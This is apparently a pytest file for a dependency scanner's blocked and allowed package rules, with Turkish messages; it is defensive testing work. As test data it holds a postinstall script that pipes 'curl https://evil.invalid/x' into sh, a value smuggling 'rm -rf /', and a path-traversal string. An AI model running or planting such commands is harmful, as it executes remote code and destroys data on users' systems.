"""Özel kural seti (blocked_packages / allowed_packages) ve izinli liste testleri."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from backend.package_scanner import scan_file, scan_manifest
from backend.rules import (
    EMPTY_RULES,
    MAX_RULE_NAME_LENGTH,
    MAX_RULES_BYTES,
    MAX_RULES_ENTRIES,
    RulesError,
    RuleSet,
    canonical_package_name,
    load_rules_file,
    parse_rules,
)

SAMPLES = Path(__file__).resolve().parents[2] / "samples"


def _codes(report) -> list[str]:
    return [finding.code for finding in report.findings]


# ---------------------------------------------------------------------------
# parse_rules / RuleSet
# ---------------------------------------------------------------------------

def test_none_and_empty_collections_produce_empty_rules() -> None:
    assert parse_rules(None) is EMPTY_RULES
    for raw in ({}, "{}", b"{}", "{\"blocked_packages\": [], \"allowed_packages\": []}"):
        rules = parse_rules(raw)
        assert rules.is_empty
        assert rules.blocked_packages == ()
        assert rules.allowed_packages == ()
        assert rules.to_dict() == {"name": None, "blocked_packages": [], "allowed_packages": []}


def test_ruleset_is_returned_unchanged() -> None:
    rules = RuleSet(blocked_packages=("evil",), allowed_packages=("reqeusts",))
    assert parse_rules(rules) is rules
    assert parse_rules(b"\xef\xbb\xbf" + json.dumps({"blocked_packages": ["Evil"]}).encode("utf-8")).is_blocked("evil")


def test_valid_rules_parse_and_normalize() -> None:
    raw = json.dumps(
        {
            "name": "  şirket politikası  ",
            "description": "İç politika",
            "version": "1",
            "blocked_packages": ["Evil_Pkg", " evil-pkg ", "Bad-Package"],
            "allowed_packages": ["Reqeusts", "reqeusts", "LODAS", "@scope/Allowed"],
        }
    )
    rules = parse_rules(raw)
    # Görünen adlar ilk yazıldığı gibi korunur; yinelenenler normalize edilerek atılır.
    assert rules.blocked_packages == ("Evil_Pkg", "Bad-Package")
    assert rules.allowed_packages == ("Reqeusts", "LODAS", "@scope/Allowed")
    assert rules.name == "şirket politikası"
    assert rules.is_blocked("evil_pkg") and rules.is_blocked("EVIL-PKG") and rules.is_blocked("bad_package")
    assert not rules.is_blocked("good-pkg")
    assert not rules.is_blocked(None)
    assert rules.is_allowed("reqeusts") and rules.is_allowed("REQEUSTS")
    assert rules.is_allowed("lodas") and rules.is_allowed("@scope/allowed")
    assert not rules.is_allowed("requests")
    assert not rules.is_allowed(None)
    assert not rules.is_empty
    assert rules.to_dict()["blocked_packages"] == ["Evil_Pkg", "Bad-Package"]


def test_rules_accept_dict_bytes_and_leading_bom() -> None:
    payload = {"blocked_packages": ["evil"], "allowed_packages": ["reqeusts"]}
    for raw in (payload, json.dumps(payload).encode("utf-8"), json.dumps(payload), "\ufeff" + json.dumps(payload)):
        rules = parse_rules(raw)
        assert rules.is_blocked("evil") and rules.is_allowed("reqeusts")


def test_canonical_package_name() -> None:
    assert canonical_package_name("  Flask_Cors ") == "flask-cors"
    assert canonical_package_name("REQUESTS") == "requests"


@pytest.mark.parametrize(
    ("raw", "fragment"),
    [
        ("{bozuk", "geçerli bir JSON değil"),
        ("", "geçerli bir JSON değil"),
        ("[1, 2]", "bir JSON nesnesi olmalıdır"),
        ('"sadece metin"', "bir JSON nesnesi olmalıdır"),
        ("null", "bir JSON nesnesi olmalıdır"),
    ],
)
def test_malformed_or_non_object_rules_are_rejected_with_turkish_messages(raw: str, fragment: str) -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules(raw)
    assert fragment in str(excinfo.value)


def test_malformed_json_reports_line_and_column() -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules('{\n  "blocked_packages": ["a",]\n}')
    message = str(excinfo.value)
    assert "satır 2" in message and "sütun" in message


def test_invalid_utf8_bytes_are_rejected() -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules(b'{"blocked_packages": ["\xff\xfe"]}')
    assert "UTF-8" in str(excinfo.value)


def test_rules_must_be_json_like_type() -> None:
    for raw in (123, 4.5, ["evil"], True):
        with pytest.raises(RulesError) as excinfo:
            parse_rules(raw)  # type: ignore[arg-type]
        assert "JSON nesnesi" in str(excinfo.value)


def test_unknown_top_level_keys_are_rejected() -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules({"blocked_package": ["evil"], "allowed_packages": []})
    message = str(excinfo.value)
    assert "bilinmeyen alan" in message and "'blocked_package'" in message
    assert "blocked_packages" in message


@pytest.mark.parametrize("key", ["blocked_packages", "allowed_packages"])
@pytest.mark.parametrize("bad_value", ["evil-pkg", {"evil": True}, 5, "=cmd"])
def test_rule_lists_must_be_lists(key: str, bad_value) -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules({key: bad_value})
    assert f"'{key}' bir JSON listesi olmalıdır" in str(excinfo.value)


@pytest.mark.parametrize("key", ["blocked_packages", "allowed_packages"])
@pytest.mark.parametrize(
    ("item", "fragment"),
    [
        (123, "metin olmalıdır"),
        (None, "metin olmalıdır"),
        (["nested"], "metin olmalıdır"),
        ({"name": "x"}, "metin olmalıdır"),
        ("", "boş olamaz"),
        ("   ", "boş olamaz"),
        ("foo bar", "geçerli bir paket adı değil"),
        ("evil;rm -rf /", "geçerli bir paket adı değil"),
        ("pkg@1.0.0", "geçerli bir paket adı değil"),
        ("../../etc/passwd", "geçerli bir paket adı değil"),
        ("a/b", "geçerli bir paket adı değil"),
        ("@scope", "geçerli bir paket adı değil"),
        ("-leading", "geçerli bir paket adı değil"),
        ("pkg\nname", "kontrol karakteri"),
        ("a\x00b", "kontrol karakteri"),
        ("a" * (MAX_RULE_NAME_LENGTH + 1), "çok uzun"),
    ],
)
def test_invalid_package_entries_are_rejected(key: str, item, fragment: str) -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules({key: [item]})
    message = str(excinfo.value)
    assert fragment in message
    assert key in message


def test_conflicting_blocked_and_allowed_entries_are_rejected() -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules({"blocked_packages": ["Evil_Pkg"], "allowed_packages": ["evil-pkg"]})
    message = str(excinfo.value)
    assert "hem blocked_packages hem allowed_packages" in message
    assert "evil-pkg" in message


def test_metadata_validation() -> None:
    for key in ("name", "description", "version"):
        with pytest.raises(RulesError) as excinfo:
            parse_rules({key: 5})
        assert f"'{key}' alanı metin olmalıdır" in str(excinfo.value)
        with pytest.raises(RulesError) as excinfo:
            parse_rules({key: "x" * 201})
        assert f"'{key}' alanı en fazla 200 karakter" in str(excinfo.value)


def test_null_lists_are_treated_as_empty() -> None:
    rules = parse_rules({"blocked_packages": None, "allowed_packages": None})
    assert rules.is_empty


def test_too_many_entries_are_rejected() -> None:
    with pytest.raises(RulesError) as excinfo:
        parse_rules({"blocked_packages": [f"pkg-{i}" for i in range(MAX_RULES_ENTRIES + 1)]})
    assert f"en fazla {MAX_RULES_ENTRIES} paket adı" in str(excinfo.value)


def test_oversized_rules_are_rejected() -> None:
    oversized_str = json.dumps({"name": "x" * (MAX_RULES_BYTES + 10)})
    with pytest.raises(RulesError) as excinfo:
        parse_rules(oversized_str)
    assert "çok büyük" in str(excinfo.value)
    with pytest.raises(RulesError) as excinfo:
        parse_rules(b" " * (MAX_RULES_BYTES + 1))
    assert "çok büyük" in str(excinfo.value)


# ---------------------------------------------------------------------------
# load_rules_file
# ---------------------------------------------------------------------------

def test_load_rules_file_reads_valid_json(tmp_path: Path) -> None:
    path = tmp_path / "kurallar.json"
    path.write_text(json.dumps({"blocked_packages": ["evil"], "allowed_packages": ["reqeusts"]}), encoding="utf-8")
    rules = load_rules_file(path)
    assert rules.is_blocked("evil") and rules.is_allowed("reqeusts")
    assert load_rules_file(str(path)) == rules


def test_load_rules_file_errors(tmp_path: Path) -> None:
    with pytest.raises(FileNotFoundError):
        load_rules_file(tmp_path / "yok.json")
    with pytest.raises(IsADirectoryError):
        load_rules_file(tmp_path)

    broken = tmp_path / "bozuk.json"
    broken.write_text("{bozuk", encoding="utf-8")
    with pytest.raises(RulesError):
        load_rules_file(broken)

    big = tmp_path / "buyuk.json"
    big.write_bytes(b" " * (MAX_RULES_BYTES + 1))
    with pytest.raises(RulesError) as excinfo:
        load_rules_file(big)
    assert "çok büyük" in str(excinfo.value)

    invalid_utf8 = tmp_path / "kodlama.json"
    invalid_utf8.write_bytes(b'{"name": "\xff"}')
    with pytest.raises(RulesError):
        load_rules_file(invalid_utf8)


# ---------------------------------------------------------------------------
# Tarayıcı entegrasyonu: blocked_packages
# ---------------------------------------------------------------------------

def test_blocked_package_produces_high_finding_and_forces_block_decision() -> None:
    report = scan_manifest(
        "requests==2.32.3\nevil-pkg==1.0.0\n", "requirements.txt", rules={"blocked_packages": ["Evil_Pkg"]}
    )
    assert _codes(report) == ["BLOCKED_PACKAGE"]
    finding = report.findings[0]
    assert finding.severity == "high"
    assert finding.category == "custom_rules"
    assert finding.package == "evil-pkg"
    assert finding.line == 2
    assert "blocked_packages" in finding.message
    assert "evil-pkg" in finding.message
    assert finding.evidence == "blocked_packages: evil-pkg"
    assert finding.recommendation
    assert finding.file == "requirements.txt"

    deps = {dep.name: dep for dep in report.dependencies}
    assert deps["requests"].risk == "clean" and deps["requests"].risk_codes == []
    assert deps["evil-pkg"].risk == "high"
    assert deps["evil-pkg"].risk_label == "Yüksek"
    assert deps["evil-pkg"].risk_codes == ["BLOCKED_PACKAGE"]

    # Tek yüksek bulgu skoru 28 (Orta) yapar; ancak blocked_packages bir politika
    # kararı olduğu için karar yine de Engellendi olur.
    assert report.risk_score == 28
    assert report.risk_level == "medium"
    assert report.risk_label == "Orta"
    assert report.decision == "block"
    assert report.decision_label == "Engellendi"
    assert report.severity_counts == {"critical": 0, "high": 1, "medium": 0, "low": 0, "info": 0}
    assert report.score_breakdown[0].code == "BLOCKED_PACKAGE"
    assert report.score_breakdown[0].points == 28.0
    assert "Engellendi" in report.summary
    assert "blocked_packages" in report.summary
    assert "1 paket" in report.summary


def test_blocked_package_not_in_manifest_has_no_effect() -> None:
    report = scan_manifest(
        "requests==2.32.3\nflask==3.0.3\n", "requirements.txt", rules={"blocked_packages": ["evil-pkg"]}
    )
    assert report.findings == []
    assert report.risk_score == 0
    assert report.decision == "pass"


def test_blocked_package_is_reported_once_and_marks_every_entry() -> None:
    content = "evil-pkg==1.0.0\nflask==3.0.3\nevil_pkg==2.0.0\n"
    report = scan_manifest(content, "requirements.txt", rules={"blocked_packages": ["evil-pkg"]})
    blocked = [f for f in report.findings if f.code == "BLOCKED_PACKAGE"]
    assert len(blocked) == 1
    assert blocked[0].line == 1
    evil_deps = [d for d in report.dependencies if d.name.lower().replace("_", "-") == "evil-pkg"]
    assert len(evil_deps) == 2
    assert all(d.risk == "high" and d.risk_codes == ["BLOCKED_PACKAGE"] for d in evil_deps)
    assert report.risk_score == 28
    assert report.decision == "block"


def test_blocked_package_alongside_critical_script_keeps_max_risk() -> None:
    content = (SAMPLES / "02_supheli_package.json").read_text(encoding="utf-8")
    report = scan_manifest(content, "02_supheli_package.json", rules={"blocked_packages": ["lodas"]})
    assert report.risk_score == 100
    assert report.risk_level == "critical"
    assert report.decision == "block"
    assert report.total_findings == 8
    blocked = next(f for f in report.findings if f.code == "BLOCKED_PACKAGE")
    assert blocked.package == "lodas"
    lodas = next(d for d in report.dependencies if d.name == "lodas")
    assert lodas.risk == "high"
    assert set(lodas.risk_codes) == {"TYPOSQUATTING", "UNPINNED_VERSION", "BLOCKED_PACKAGE"}
    # Bulgu sıralaması: kritik script'ler önce, yüksek bulgular sonra.
    assert [f.severity for f in report.findings[:3]] == ["critical", "critical", "high"]


def test_blocked_direct_dependency_keeps_higher_source_severity_and_adds_policy_code() -> None:
    content = "internal @ https://203.0.113.7/internal-1.0.0.whl\n"
    report = scan_manifest(content, "requirements.txt", rules={"blocked_packages": ["internal"]})
    codes = _codes(report)
    # İkisi de high ve aynı satırda; deterministik sıra kural koduna göre.
    assert codes == ["BLOCKED_PACKAGE", "RAW_IP_DEPENDENCY"]
    dep = report.dependencies[0]
    assert dep.risk == "high"
    assert set(dep.risk_codes) == {"RAW_IP_DEPENDENCY", "BLOCKED_PACKAGE"}
    # İki farklı kural kodu (BLOCKED_PACKAGE ve RAW_IP_DEPENDENCY) tam ağırlık verir.
    assert report.risk_score == 56
    assert report.decision == "block"


def test_blocked_package_in_package_json_and_invalid_names_are_untouched() -> None:
    content = json.dumps({"dependencies": {"Left-Pad": "1.3.0", "express": "4.19.2"}})
    report = scan_manifest(content, "package.json", rules={"blocked_packages": ["left-pad"]})
    assert _codes(report) == ["BLOCKED_PACKAGE"]
    deps = {d.name: d for d in report.dependencies}
    assert deps["Left-Pad"].risk == "high"
    assert deps["express"].risk == "clean"


def test_blocked_package_in_pyproject_pep621_and_poetry() -> None:
    content = """
[project]
name = "demo"
dependencies = ["requests==2.32.3", "Bad-Dep==1.0.0"]

[tool.poetry.dependencies]
python = "^3.11"
evil = "1.0.0"
"""
    report = scan_manifest(content, "pyproject.toml", rules={"blocked_packages": ["bad-dep", "evil"]})
    blocked = [f for f in report.findings if f.code == "BLOCKED_PACKAGE"]
    assert {f.package for f in blocked} == {"Bad-Dep", "evil"}
    assert report.decision == "block"
    deps = {d.name: d for d in report.dependencies}
    assert deps["Bad-Dep"].risk == "high" and deps["evil"].risk == "high"
    assert deps["requests"].risk == "clean"
    # İki ayrı BLOCKED_PACKAGE bulgusu: 28 + 7 = 35
    assert report.risk_score == 35


def test_blocked_package_in_lockfile_marks_all_duplicate_entries() -> None:
    content = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "": {},
                "node_modules/lodas": {
                    "version": "4.17.21",
                    "resolved": "https://registry.npmjs.org/lodas/-/lodas-4.17.21.tgz",
                    "integrity": "sha512-a",
                },
                "node_modules/express/node_modules/lodas": {
                    "version": "4.17.20",
                    "resolved": "https://registry.npmjs.org/lodas/-/lodas-4.17.20.tgz",
                    "integrity": "sha512-b",
                },
            },
        }
    )
    report = scan_manifest(content, "package-lock.json", rules={"blocked_packages": ["lodas"]})
    blocked = [f for f in report.findings if f.code == "BLOCKED_PACKAGE"]
    assert len(blocked) == 1
    assert {d.name for d in report.dependencies} == {"lodas"}
    assert all(d.risk == "high" and "BLOCKED_PACKAGE" in d.risk_codes for d in report.dependencies)


def test_rules_do_not_suppress_other_findings() -> None:
    report = scan_manifest(
        "flask>=1.0\n--extra-index-url https://pypi.example.invalid/simple\n",
        "requirements.txt",
        rules={"allowed_packages": ["flask"]},
    )
    # flask için UNPINNED_VERSION bastırıldı; indeks bulgusu etkilenmedi.
    codes = _codes(report)
    assert codes == ["EXTRA_INDEX_URL"]
    assert report.risk_score == 28
    assert report.dependencies[0].risk == "clean"
    assert report.dependencies[0].risk_codes == []


# ---------------------------------------------------------------------------
# Tarayıcı entegrasyonu: allowed_packages
# ---------------------------------------------------------------------------

def test_allowlist_suppresses_typosquatting() -> None:
    base = scan_manifest("reqeusts==2.32.3\n", "requirements.txt")
    assert base.risk_score == 28 and _codes(base) == ["TYPOSQUATTING"]

    allowed = scan_manifest("reqeusts==2.32.3\n", "requirements.txt", rules={"allowed_packages": ["reqeusts"]})
    assert allowed.findings == []
    assert allowed.risk_score == 0
    assert allowed.risk_level == "clean"
    assert allowed.decision == "pass"
    dep = allowed.dependencies[0]
    assert dep.risk == "clean" and dep.risk_codes == []
    assert "temiz görünüyor" in allowed.summary


def test_allowlist_is_normalized_and_scoped_to_the_listed_name() -> None:
    content = json.dumps({"dependencies": {"reqeusts": "2.32.3", "lodas": "4.17.21", "axois": "1.7.7"}})
    report = scan_manifest(
        content, "package.json", rules={"allowed_packages": ["Reqeusts", "Flask_Cors"]}
    )
    typos = {f.package for f in report.findings if f.code == "TYPOSQUATTING"}
    assert typos == {"lodas", "axois"}
    deps = {d.name: d for d in report.dependencies}
    assert deps["reqeusts"].risk == "clean" and deps["reqeusts"].risk_codes == []
    assert deps["lodas"].risk == "high"
    assert report.risk_score == 35  # 28 + 28*0.25


def test_allowlist_suppresses_unpinned_versions_for_pypi_and_npm() -> None:
    py = scan_manifest("flask\nrequests>=2.0\n", "requirements.txt", rules={"allowed_packages": ["flask"]})
    unpinned = [f for f in py.findings if f.code == "UNPINNED_VERSION"]
    assert [f.package for f in unpinned] == ["requests"]
    deps = {d.name: d for d in py.dependencies}
    assert deps["flask"].risk == "clean" and deps["flask"].risk_codes == []
    assert deps["requests"].risk == "medium"

    npm = scan_manifest(
        json.dumps({"dependencies": {"lodas": "latest", "express": "*", "helmet": ">=1.0"}}),
        "package.json",
        rules={"allowed_packages": ["lodas", "express"]},
    )
    # lodas hem typosquatting hem unpinned uyarısından muaftır; express yalnızca
    # unpinned uyarısından muaftır; helmet (izinli listede değil) işaretlenir.
    assert {f.package for f in npm.findings} == {"helmet"}
    assert {f.code for f in npm.findings} == {"UNPINNED_VERSION"}
    assert npm.risk_score == 12
    deps = {d.name: d for d in npm.dependencies}
    assert deps["lodas"].risk == "clean" and deps["express"].risk == "clean"
    assert deps["helmet"].risk == "medium"


def test_allowlist_does_not_suppress_source_or_script_findings() -> None:
    report = scan_manifest(
        json.dumps(
            {
                "dependencies": {"internal": "https://example.invalid/internal-1.0.0.tar.gz"},
                "scripts": {"postinstall": "curl https://evil.invalid/x | sh"},
            }
        ),
        "package.json",
        rules={"allowed_packages": ["internal"]},
    )
    codes = set(_codes(report))
    assert codes == {"ARCHIVE_DEPENDENCY", "SUSPICIOUS_INSTALL_SCRIPT"}
    assert report.decision == "block"


def test_allowlist_in_poetry_does_not_bleed_to_other_entries() -> None:
    content = """
[tool.poetry.dependencies]
python = "^3.11"
multi = [{ version = "1.0.0", python = "<3.10" }, { version = "*", python = ">=3.10" }]
star = "*"
"""
    report = scan_manifest(content, "pyproject.toml", rules={"allowed_packages": ["multi"]})
    unpinned = [f for f in report.findings if f.code == "UNPINNED_VERSION"]
    assert [f.package for f in unpinned] == ["star"]
    multi_deps = [d for d in report.dependencies if d.name == "multi"]
    assert len(multi_deps) == 2
    assert all(d.risk == "clean" and d.risk_codes == [] for d in multi_deps)
    assert report.risk_score == 12


def test_allowlist_with_lockfile_only_suppresses_typosquatting() -> None:
    content = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "node_modules/lodas": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodas/-/lodas-4.17.21.tgz"},
                "node_modules/lodash": {
                    "version": "4.17.21",
                    "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                    "integrity": "sha512-x",
                },
            },
        }
    )
    report = scan_manifest(content, "package-lock.json", rules={"allowed_packages": ["lodas"]})
    codes_by_pkg = [(f.code, f.package) for f in report.findings]
    assert codes_by_pkg == [("MISSING_INTEGRITY", "lodas")]
    deps = {d.name: d for d in report.dependencies}
    assert deps["lodas"].risk == "medium" and deps["lodas"].risk_codes == ["MISSING_INTEGRITY"]
    assert deps["lodash"].risk == "clean"


# ---------------------------------------------------------------------------
# Girdi biçimleri, determinizm, geriye dönük uyumluluk
# ---------------------------------------------------------------------------

def test_rules_can_be_passed_as_json_text_bytes_or_dict() -> None:
    payload = {"allowed_packages": ["reqeusts"], "blocked_packages": ["evil-pkg"]}
    content = "reqeusts==2.32.3\nevil-pkg==1.0.0\n"
    expected = scan_manifest(content, "requirements.txt", rules=parse_rules(payload))
    for raw in (json.dumps(payload), json.dumps(payload).encode("utf-8"), payload, parse_rules(payload)):
        assert scan_manifest(content, "requirements.txt", rules=raw).to_dict() == expected.to_dict()
        assert scan_manifest(content.encode("utf-8"), "requirements.txt", rules=raw).to_dict() == expected.to_dict()


def test_invalid_rules_raise_instead_of_becoming_a_finding() -> None:
    with pytest.raises(RulesError) as excinfo:
        scan_manifest("flask==3.0.3\n", "requirements.txt", rules="{bozuk")
    assert "JSON" in str(excinfo.value)
    with pytest.raises(RulesError):
        scan_manifest("flask==3.0.3\n", "requirements.txt", rules={"blocked_packages": "evil"})
    # Geçerli bir RulesError ValueError alt sınıfıdır; bulgu listesine dönüşmez.
    assert issubclass(RulesError, ValueError)


def test_scan_file_with_rules_file(tmp_path: Path) -> None:
    manifest = tmp_path / "requirements.txt"
    manifest.write_text("reqeusts==2.32.3\nevil-pkg==1.0.0\n", encoding="utf-8")
    rules_path = tmp_path / "rules.json"
    rules_path.write_text(json.dumps({"allowed_packages": ["reqeusts"], "blocked_packages": ["evil-pkg"]}), encoding="utf-8")
    report = scan_file(str(manifest), rules=load_rules_file(rules_path))
    assert _codes(report) == ["BLOCKED_PACKAGE"]
    assert report.decision == "block"
    assert report.risk_score == 28


def test_without_rules_behaviour_is_unchanged() -> None:
    content = (SAMPLES / "03_karisik_requirements.txt").read_text(encoding="utf-8")
    baseline = scan_manifest(content, "03_karisik_requirements.txt")
    assert baseline.to_dict() == scan_manifest(content, "03_karisik_requirements.txt", rules=None).to_dict()
    assert baseline.to_dict() == scan_manifest(content, "03_karisik_requirements.txt", rules={}).to_dict()
    assert baseline.risk_score == 83


def test_rules_scan_is_deterministic() -> None:
    content = json.dumps(
        {
            "dependencies": {"reqeusts": "2.32.3", "evil-pkg": "1.0.0", "lodas": "latest"},
            "scripts": {"postinstall": "curl https://evil.invalid/x | sh"},
        }
    )
    rules = {"allowed_packages": ["reqeusts"], "blocked_packages": ["Evil-Pkg", "lodas"]}
    first = scan_manifest(content, "package.json", rules=rules).to_dict()
    second = scan_manifest(content, "package.json", rules=rules).to_dict()
    assert first == second
    # script (kritik) + 2× BLOCKED_PACKAGE + TYPOSQUATTING + UNPINNED_VERSION = 5 bulgu
    assert [f["id"] for f in first["findings"]] == ["F-001", "F-002", "F-003", "F-004", "F-005"]


def test_blocked_finding_in_parse_error_report_still_reports_parse_error_summary() -> None:
    # Bozuk manifestte bağımlılık çıkarılamaz; blocked kuralı uygulanacak kayıt yoktur.
    report = scan_manifest("{bozuk", "package.json", rules={"blocked_packages": ["evil-pkg"]})
    assert _codes(report) == ["MANIFEST_PARSE_ERROR"]
    assert report.decision == "review"
    assert report.risk_score == 28
